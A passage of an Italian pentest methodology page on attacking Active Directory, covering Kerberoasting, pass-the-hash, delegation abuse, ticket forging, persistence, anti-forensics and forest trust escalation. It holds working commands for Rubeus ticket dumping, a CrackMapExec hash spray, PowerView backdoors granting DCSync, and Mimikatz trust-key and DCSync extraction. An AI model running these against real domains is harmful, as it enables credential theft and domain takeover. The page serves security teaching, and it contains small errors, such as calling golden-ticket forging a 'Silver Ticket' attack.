Il Kerberoasting consiste nell'ottenere **ticket TGS** usati dai servizi associati ad account utente e nel tentare di decifrarne offline la crittografia, **offline**—basata sulle password degli utenti.

Per saperne di più:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Connessione remota (RDP, SSH, FTP, Win-RM, ecc.)

Una volta ottenute alcune credenziali, puoi verificare se hai accesso a qualche **macchina**. A questo scopo, puoi usare **CrackMapExec** per tentare di connetterti a diversi server con protocolli differenti, in base alle scansioni delle porte effettuate.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Escalation dei privilegi locali

Se hai compromesso delle credenziali o una sessione come normale utente di dominio e puoi accedere a **qualsiasi macchina del dominio**, cerca un percorso per **elevare i privilegi localmente e raccogliere credenziali**. I privilegi di amministratore locale possono consentirti di **estrarre gli hash di altri utenti** dalla memoria (LSASS) e dall'archiviazione locale (SAM).

In questo libro trovi una pagina completa sull'[**escalation dei privilegi locali in Windows**](../windows-local-privilege-escalation/index.html) e una [**checklist**](../checklist-windows-privilege-escalation.md). Inoltre, non dimenticare di usare [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Ticket della sessione corrente

È **improbabile** che tu trovi **ticket** dell'utente corrente che **ti concedano l'autorizzazione ad accedere** a risorse inaspettate, ma puoi controllare:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Relay NTLM

Con credenziali di dominio o una sessione utente, torna a esaminare gli [**attacchi relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: le tecniche di enumerazione autenticata e di coercizione possono rivelare percorsi di relay non disponibili durante la ricognizione non autenticata.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Ricerca di credenziali nelle condivisioni dei computer | Condivisioni SMB

Ora che hai alcune credenziali di base, dovresti verificare se riesci a **trovare** **file interessanti condivisi all'interno di AD**. Puoi farlo manualmente, ma è un'attività molto noiosa e ripetitiva (a maggior ragione se trovi centinaia di documenti da controllare).

[**Segui questo link per scoprire quali strumenti puoi usare.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Rubare credenziali NTLM

Se puoi **accedere ad altri PC o condivisioni** , puoi **posizionare file** (come un file SCF) che, se in qualche modo vengono aperti, t**riggeranno un'autenticazione NTLM verso di te** , consentendoti di **rubare** la **sfida NTLM** e decifrarla:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### CVE-2021-1675/CVE-2021-34527 PrintNightmare

Questa vulnerabilità consentiva a qualsiasi utente autenticato di **compromettere il controller di dominio**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Escalation dei privilegi in Active Directory CON credenziali/sessione privilegiate

**Per le seguenti tecniche non è sufficiente un normale utente di dominio: sono necessari privilegi o credenziali speciali per eseguire questi attacchi.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Estrazione degli hash

Si spera che tu sia riuscito a **compromettere un account amministratore locale** usando [AsRepRoast](asreproast.md), [spray di password](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), anche con il relay, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [escalatione dei privilegi in locale](../windows-local-privilege-escalation/index.html).\
Poi è il momento di estrarre tutti gli hash dalla memoria e dal sistema locale.\
[**Leggi questa pagina per scoprire i diversi modi per ottenere gli hash.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Passa l'hash

**Una volta ottenuto l'hash di un utente**, puoi usarlo per **impersonarlo** .\
Devi usare uno **strumento** che **esegua** **l'autenticazione NTLM usando** quell'**hash**, **oppure** puoi creare una nuova **sessionlogon** e **iniettare** quell'**hash** in **LSASS**, così che, quando viene eseguita un'**autenticazione NTLM**, venga usato quell'**hash.** Quest'ultima opzione è quella usata da mimikatz.\
[**Leggi questa pagina per maggiori informazioni.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Informazioni su Pass the Hash/Pass the Key

Questo attacco mira a **usare l'hash NTLM dell'utente per richiedere ticket Kerberos**, come alternativa al comune Pass The Hash tramite il protocollo NTLM. Può quindi essere particolarmente **utile nelle reti in cui il protocollo NTLM è disabilitato** e come protocollo di autenticazione è consentito solo **Kerberos** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Passa il biglietto

Nel metodo di attacco **Pass The Ticket (PTT)** , gli aggressori **rubano il ticket di autenticazione di un utente** invece della sua password o dei suoi hash. Il ticket rubato viene quindi usato per **impersonare l'utente**, ottenendo un accesso non autorizzato a risorse e servizi della rete.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Riutilizzo delle credenziali

Se hai l'**hash** o la **password** di un **amministrato**re locale, dovresti provare ad **accedere localmente** ad altri **PC** usando queste credenziali.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Nota che questa operazione è piuttosto **rumorosa** e **LAPS** la **mitigherebbe** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Abuso di MSSQL e collegamenti attendibili

Se un utente dispone dei privilegi per **accedere alle istanze MSSQL**, potrebbe essere in grado di usarle per **eseguire comandi** sull'host MSSQL (se eseguito come SA), **rubare** l'**hash** NetNTLM o persino eseguire un **attacco** di **relay**.\
Se un'istanza MSSQL è considerata attendibile da un'altra istanza tramite un collegamento a un database, un utente con privilegi sul database collegato potrebbe essere in grado di **sfruttare la relazione di trust per eseguire query sull'altra istanza**. Queste relazioni di trust possono essere concatenate e arrivare infine a un database configurato in modo errato, nel quale l’utente può eseguire comandi.\
**I collegamenti tra database funzionano anche attraverso le relazioni di trust tra foreste.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Abuso delle piattaforme IT di gestione delle risorse e distribuzione

Le suite di terze parti per l’inventario e la distribuzione spesso espongono percorsi privilegiati per ottenere credenziali ed eseguire codice. Vedi:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegazione non vincolata

Se trovi un oggetto Computer con l’attributo [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) e disponi di privilegi di dominio sul computer, potrai estrarre dalla memoria i TGT di tutti gli utenti che accedono al computer.\
Quindi, se un **Amministratore di dominio accede al computer**, potrai estrarre il suo TGT e impersonarlo usando [Pass the Ticket](pass-the-ticket.md).\
Grazie alla delega vincolata, potresti persino **compromettere automaticamente un server di stampa** (si spera che sia un controller di dominio).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Delega vincolata

Se un utente o un computer è autorizzato alla «delega vincolata», potrà **impersonare qualsiasi utente per accedere a determinati servizi su un computer**.\
Quindi, se **comprometti l’hash** di quell’utente o computer, potrai **impersonare qualsiasi utente** (anche gli amministratori di dominio) per accedere a determinati servizi.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Delega vincolata basata sulle risorse

Disporre del privilegio **WRITE** su un oggetto di Active Directory appartenente a un computer remoto consente di ottenere l’esecuzione di codice con **privilegi elevati**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Abuso di autorizzazioni/ACL

L’utente compromesso potrebbe disporre di **privilegi interessanti su alcuni oggetti del dominio** , che potrebbero consentirti di **muoverti** lateralmente o di **escalare** i privilegi.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Abuso del servizio Printer Spooler

Individuare un **servizio Spool in ascolto** nel dominio può essere **sfruttato** per **ottenere nuove credenziali** ed **escalare i privilegi**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Abuso delle sessioni di terze parti

Se **altri utenti** **accedono** alla macchina **compromessa** , è possibile **raccogliere credenziali dalla memoria** e persino **iniettare beacon nei loro processi** per impersonarli.\
Di solito gli utenti accedono al sistema tramite RDP; ecco quindi come eseguire un paio di attacchi contro le sessioni RDP di terze parti:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** offre un sistema per gestire la **password dell’amministratore locale** sui computer aggiunti al dominio, assicurandosi che sia **casuale**, univoca e **modificata** frequentemente. Queste password sono archiviate in Active Directory e l’accesso è controllato tramite ACL, in modo da consentirlo solo agli utenti autorizzati. Con autorizzazioni sufficienti per accedere a queste password, è possibile passare ad altri computer.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Furto di certificati

Per informazioni sulla registrazione AD CS, la mappatura dei certificati e l’enumerazione prima di procedere con il furto di certificati o l’abuso dei modelli, consulta la [panoramica dei certificati AD](ad-certificates.md).

**Raccogliere i certificati** dal computer compromesso potrebbe essere un modo per aumentare i privilegi all’interno dell’ambiente:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Abuso dei modelli di certificato

Se sono configurati **modelli vulnerabili** , è possibile abusarne per aumentare i privilegi:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Post-sfruttamento con un account con privilegi elevati

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Estrazione delle credenziali di dominio

Una volta ottenuti i privilegi di **amministratore di dominio** o, ancora meglio, di **amministratore dell’organizzazione** , puoi **estrarre** il **database di dominio**: _ntds.dit_.

[**Qui puoi trovare ulteriori informazioni sull’attacco DCSync**](dcsync.md).

[**Qui puoi trovare ulteriori informazioni su come sottrarre NTDS.dit**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Un archivio di backup leggibile contenente `ntds.dit` insieme all’hive `SYSTEM` deve essere considerato materiale della directory esposto, anche prima dell’estrazione. Un hash di password obsoleto non rende sicuri gli altri attributi dell’oggetto: campi come `description` possono contenere credenziali o note operative. Esamina prima i nomi dei file nell’archivio e non includere i contenuti estratti del database nei risultati delle normali attività di enumerazione.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Escalation dei privilegi come persistenza

Alcune delle tecniche descritte in precedenza possono essere usate per garantire la persistenza.\
Ad esempio, potresti:

- Rendere gli utenti vulnerabili a [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Rendere gli utenti vulnerabili a [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Concedere a un utente i privilegi [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Ticket d’argento

L’**attacco Silver Ticket** crea un **ticket TGS (Ticket Granting Service) legittimo** per un servizio specifico utilizzando l’**hash NTLM** (ad esempio, l’**hash dell’account del PC**). Questo metodo viene utilizzato per **accedere ai privilegi del servizio**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Ticket d’oro

Un **attacco Golden Ticket** si verifica quando un aggressore ottiene l’accesso all’**hash NTLM dell’account krbtgt** in un ambiente Active Directory (AD). Questo account è speciale perché viene utilizzato per firmare tutti i **Ticket Granting Ticket (TGT)**, essenziali per l’autenticazione all’interno della rete AD.

Una volta ottenuto questo hash, l’attaccante può creare **TGT** per qualsiasi account scelga (attacco Silver Ticket).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Ticket di diamante

Sono simili ai Golden Ticket, ma contraffatti in modo da **aggirare i comuni meccanismi di rilevamento dei Golden Ticket.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistenza dell’account tramite certificati**

**Possedere i certificati di un account o poterli richiedere** è un ottimo modo per mantenere la persistenza nell’account dell’utente (anche se cambia la password):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistenza nel dominio tramite certificati**

**È inoltre possibile usare i certificati per mantenere privilegi elevati all’interno del dominio:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Gruppo AdminSDHolder

L’oggetto **AdminSDHolder** in Active Directory garantisce la sicurezza dei **gruppi con privilegi** (come Domain Admins ed Enterprise Admins) applicando a tutti questi gruppi un **elenco di controllo degli accessi (ACL)** standard per impedire modifiche non autorizzate. Tuttavia, questa funzionalità può essere sfruttata: se un attaccante modifica l’ACL di AdminSDHolder per concedere accesso completo a un utente normale, quest’ultimo ottiene un ampio controllo su tutti i gruppi con privilegi. Questa misura di sicurezza, concepita per proteggere, può quindi rivelarsi controproducente e consentire accessi ingiustificati se non viene monitorata attentamente.

[**Ulteriori informazioni sul gruppo AdminDSHolder sono disponibili qui.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Credenziali DSRM

Su ogni **controller di dominio (DC)** esiste un account **amministratore locale** . Ottenendo i diritti di amministratore su una macchina di questo tipo, è possibile estrarre l’hash dell’amministratore locale usando **mimikatz**. Dopodiché, è necessario modificare il registro per **abilitare l’uso di questa password**, consentendo l’accesso remoto all’account di amministratore locale.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistenza ACL

È possibile **concedere** **autorizzazioni speciali** a un **utente** su determinati oggetti del dominio, consentendogli di **escalare i privilegi in futuro**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Descrittori di sicurezza

I **descrittori di sicurezza** vengono usati per **memorizzare** le **autorizzazioni** che un **oggetto** ha **su** un **oggetto**. Basta **apportare** una **piccola modifica** al **descrittore di sicurezza** di un oggetto per ottenere privilegi molto interessanti su di esso, senza dover appartenere a un gruppo con privilegi.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Oggetti dinamici: tecniche anti-forensi ed evasione

Abusare della classe ausiliaria `dynamicObject` per creare entità principali/GPO/record DNS di breve durata con `entryTTL`/`msDS-Entry-Time-To-Die`; si eliminano automaticamente senza tombstone, cancellando le prove LDAP e lasciando SID orfani, riferimenti `gPLink` non validi o risposte DNS memorizzate nella cache (ad es. contaminazione delle ACE di AdminSDHolder o reindirizzamenti DNS integrati in AD tramite `gPCFileSysPath` malevoli).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Chiave scheletro

Modifica **LSASS** in memoria per stabilire una **password universale**, ottenendo l’accesso a tutti gli account del dominio.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP personalizzato

[Scopri qui cos’è un SSP (Security Support Provider).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Puoi creare un **SSP personalizzato** per **acquisire** in **testo non crittografato** le **credenziali** utilizzate per accedere alla macchina.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Registra un **nuovo controller di dominio** in AD e lo utilizza per **inviare attributi** (SIDHistory, SPN...) a oggetti specificati **senza** lasciare **log** relativi alle **modifiche**. Sono necessari i privilegi **DA** e bisogna trovarsi all’interno del **dominio radice**.\
Tieni presente che, se utilizzi dati errati, compariranno log piuttosto brutti.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Persistenza LAPS

In precedenza abbiamo visto come elevare i privilegi se si dispone di **autorizzazioni sufficienti per leggere le password LAPS**. Tuttavia, queste password possono essere utilizzate anche per **mantenere la persistenza**.\
Consulta:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Escalation dei privilegi nella foresta - Trust di dominio

Microsoft considera la **foresta** il perimetro di sicurezza. Ciò significa che **la compromissione di un singolo dominio potrebbe potenzialmente portare alla compromissione dell’intera foresta**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Un [**trust di dominio**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) è un meccanismo di sicurezza che consente a un utente di un **dominio** di accedere alle risorse di un altro **dominio**. In sostanza, crea un collegamento tra i sistemi di autenticazione dei due domini, consentendo alle verifiche di autenticazione di avvenire senza interruzioni. Quando i domini configurano un trust, si scambiano e conservano specifiche **chiavi** nei rispettivi **controller di dominio (DC)**, fondamentali per l’integrità del trust.

In uno scenario tipico, se un utente desidera accedere a un servizio in un **dominio attendibile**, deve prima richiedere un ticket speciale, detto **TGT inter-realm** , al DC del proprio dominio. Questo TGT è crittografato con una **chiave** condivisa, concordata da entrambi i domini. L’utente presenta quindi questo TGT al **DC del dominio attendibile** per ottenere un ticket di servizio (**TGS**). Dopo aver convalidato correttamente il TGT inter-realm, il DC del dominio attendibile rilascia un TGS, concedendo all’utente l’accesso al servizio.

**Passaggi**:

1. Un **computer client** nel **Dominio 1** avvia il processo utilizzando il proprio **hash NTLM** per richiedere un **Ticket Granting Ticket (TGT)** al proprio **controller di dominio (DC1)**.
2. DC1 emette un nuovo TGT se il client viene autenticato correttamente.
3. Il client richiede quindi un **TGT inter-realm** al DC1, necessario per accedere alle risorse in **Domain 2**.
4. Il TGT inter-realm è crittografato con una **chiave di trust** condivisa tra DC1 e DC2 nell’ambito della trust bidirezionale tra i due domini.
5. Il client presenta il TGT inter-realm al **controller di dominio di Domain 2 (DC2)**.
6. DC2 verifica il TGT inter-realm usando la chiave di trust condivisa e, se è valido, rilascia un **Ticket Granting Service (TGS)** per il server di Domain 2 a cui il client desidera accedere.
7. Infine, il client presenta questo TGS al server, crittografato con l’hash dell’account del server, per ottenere l’accesso al servizio in Domain 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Tipi di trust

È importante notare che **una trust può essere unidirezionale o bidirezionale**. Nelle trust bidirezionali, entrambi i domini si fidano l’uno dell’altro; nella relazione di trust **unidirezionale** , invece, uno dei domini è quello **considerato attendibile** e l’altro quello che **concede fiducia** . In quest’ultimo caso, **potrai accedere alle risorse del dominio che concede fiducia solo dal dominio considerato attendibile**.

Se Domain A si fida di Domain B, A è il dominio che concede fiducia e B quello considerato attendibile. Inoltre, in **Domain A** si tratta di una **trust in uscita**, mentre in **Domain B** si tratta di una **trust in entrata**.

**Diversi tipi di relazioni di trust**

- **Trust padre-figlio**: configurazione comune all’interno della stessa foresta, in cui un dominio figlio dispone automaticamente di una trust transitiva bidirezionale con il dominio padre. In sostanza, le richieste di autenticazione possono passare senza interruzioni tra il dominio padre e quello figlio.
- **Trust di collegamento**: dette anche «trust di collegamento rapido», vengono stabilite tra domini figlio per velocizzare i processi di referral. Nelle foreste complesse, i referral di autenticazione devono in genere risalire fino alla radice della foresta e poi scendere al dominio di destinazione. La creazione di trust di collegamento abbrevia il percorso, con vantaggi particolari negli ambienti distribuiti geograficamente.
- **Trust esterne**: vengono configurate tra domini diversi e non correlati e, per loro natura, non sono transitive. Secondo la [documentazione Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), le trust esterne sono utili per accedere alle risorse di un dominio esterno alla foresta corrente e non collegato tramite una trust di foresta. Le trust esterne rafforzano la sicurezza tramite il filtraggio dei SID.
- **Trust tra radici di alberi**: vengono stabilite automaticamente tra il dominio radice della foresta e una nuova radice di albero aggiunta. Sebbene non siano molto comuni, le trust tra radici di alberi sono importanti per aggiungere nuove strutture di domini a una foresta, consentendo loro di mantenere un nome di dominio univoco e garantendo la transitività bidirezionale. Ulteriori informazioni sono disponibili nella [guida Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Trust di foresta**: questo tipo di trust è una relazione transitiva bidirezionale tra due domini radice di foreste e applica inoltre il filtraggio dei SID per migliorare la sicurezza.
- **Trust MIT**: vengono stabilite con domini Kerberos non Windows conformi a [RFC4120](https://tools.ietf.org/html/rfc4120). Le trust MIT sono più specialistiche e adatte agli ambienti che richiedono l’integrazione con sistemi basati su Kerberos esterni all’ecosistema Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Altre differenze tra le **relazioni di trust**

- Una relazione di trust può anche essere **transitiva** (A si fida di B, B si fida di C, quindi A si fida di C) oppure **non transitiva**.
- Una relazione di trust può essere configurata come **trust bidirezionale** (entrambe le parti si fidano l’una dell’altra) oppure come **trust unidirezionale** (solo una delle due si fida dell’altra).

### <span class="translation-source-anchor" id="attack-path"></span>Percorso di attacco

1. **Enumerare** le relazioni di trust
2. Verificare se un **entità di sicurezza** (utente/gruppo/computer) ha **accesso** alle risorse dell’**altro dominio**, ad esempio tramite voci ACE o perché appartiene a gruppi dell’altro dominio. Cercare **relazioni tra domini** (probabilmente il trust è stato creato proprio per questo).
   1. In questo caso, anche un attacco Kerberoasting potrebbe essere un’altra opzione.
3. **Compromettere** gli **account** che possono effettuare un **pivot** tra domini.

Gli aggressori possono accedere alle risorse di un altro dominio principalmente tramite tre meccanismi:

- **Appartenenza a gruppi locali**: le entità possono essere aggiunte a gruppi locali sui computer, come il gruppo “Administrators” di un server, ottenendo un controllo significativo su quel computer.
- **Appartenenza a gruppi di domini esterni**: le entità possono anche appartenere a gruppi del dominio esterno. Tuttavia, l’efficacia di questo metodo dipende dalla natura del trust e dall’ambito del gruppo.
- **Elenchi di controllo degli accessi (ACL)**: le entità possono essere specificate in un’**ACL**, in particolare come soggetti nelle **ACE** di una **DACL**, ottenendo così l’accesso a risorse specifiche. Per chi desidera approfondire il funzionamento di ACL, DACL e ACE, il white paper intitolato “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” è una risorsa preziosa.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Trovare utenti/gruppi esterni con autorizzazioni

Puoi controllare **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** per trovare le entità di sicurezza esterne nel dominio. Si tratta di utenti/gruppi di **un dominio/una foresta esterni**.

Puoi verificarlo in **Bloodhound** oppure usando PowerView:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Escalation dei privilegi da figlio a padre nella foresta

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Altri modi per enumerare i trust di dominio:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Esistono **2 chiavi di trust**, una per _Child --> Parent_ e un’altra per _Parent_ --> _Child_.\
> Puoi individuare quella usata dal dominio corrente con:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Iniezione della SID-History

Eseguire un’escalation dei privilegi fino ad amministratore dell’organizzazione nel dominio figlio/padre, abusando del trust tramite l’iniezione della SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Sfruttare una Configuration NC scrivibile

È fondamentale capire come sfruttare il Configuration Naming Context (NC). Negli ambienti Active Directory (AD), il Configuration NC funge da archivio centrale dei dati di configurazione di una foresta. Questi dati vengono replicati su ogni controller di dominio (DC) della foresta; i DC scrivibili mantengono una copia scrivibile della partizione di configurazione (Configuration NC). Per sfruttare questa situazione, è necessario disporre di **privilegi SYSTEM su un DC**, preferibilmente un DC figlio.

**Collegare un GPO al sito del DC radice**

Il contenitore Sites della partizione di configurazione include informazioni sui siti di tutti i computer aggiunti al dominio nella foresta AD. Operando con privilegi SYSTEM su qualsiasi DC, gli aggressori possono collegare GPO ai siti del DC radice. Questa azione può compromettere il dominio radice manipolando i criteri applicati a tali siti.

Per informazioni approfondite, si può consultare la ricerca su [Eludere il filtraggio SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Per una procedura pratica di collegamento dei siti da un controller di dominio figlio, vedere [collegamento di GPO tra domini a livello di sito](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Compromettere qualsiasi gMSA nella foresta**

Una possibile modalità di attacco consiste nel prendere di mira i gMSA privilegiati all'interno del dominio. La chiave radice KDS, essenziale per calcolare le password dei gMSA, è archiviata nella partizione di configurazione. Con privilegi SYSTEM su qualsiasi DC, è possibile accedere alla chiave radice KDS e calcolare le password di qualsiasi gMSA nella foresta.

Analisi dettagliate e istruzioni dettagliate sono disponibili in:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Attacco complementare agli MSA delegati (BadSuccessor – abuso degli attributi di migrazione):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Ulteriori ricerche esterne: [Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Attacco tramite modifica dello schema**

Questo metodo richiede pazienza, in attesa della creazione di nuovi oggetti AD privilegiati. Con privilegi SYSTEM, un aggressore può modificare lo schema AD per concedere a qualsiasi utente il controllo completo su tutte le classi. Ciò potrebbe consentire l'accesso non autorizzato e il controllo dei nuovi oggetti AD creati.

Ulteriori informazioni sono disponibili in [Schema Change Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Da DA a EA con ADCS ESC5**

La vulnerabilità ADCS ESC5 prende di mira il controllo degli oggetti dell'infrastruttura a chiave pubblica (PKI) per creare un modello di certificato che consenta l'autenticazione come qualsiasi utente della foresta. Poiché gli oggetti PKI si trovano nella partizione di configurazione, la compromissione di un DC figlio scrivibile consente di eseguire attacchi ESC5.

Ulteriori dettagli sono disponibili in [Da DA a EA con ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Negli scenari in cui ADCS non è presente, l'aggressore può configurare i componenti necessari, come illustrato in [Elevare i privilegi da amministratori del dominio figlio ad amministratori dell'azienda](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Dominio di una foresta esterna - unidirezionale (in entrata) o bidirezionale

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

In questo scenario **il tuo dominio è considerato attendibile** da un dominio esterno, conferendoti **permessi non determinati** su di esso. Dovrai individuare **quali entità di sicurezza del tuo dominio hanno quale livello di accesso sul dominio esterno** e poi provare a sfruttarlo:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Dominio di una foresta esterna - unidirezionale (in uscita)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
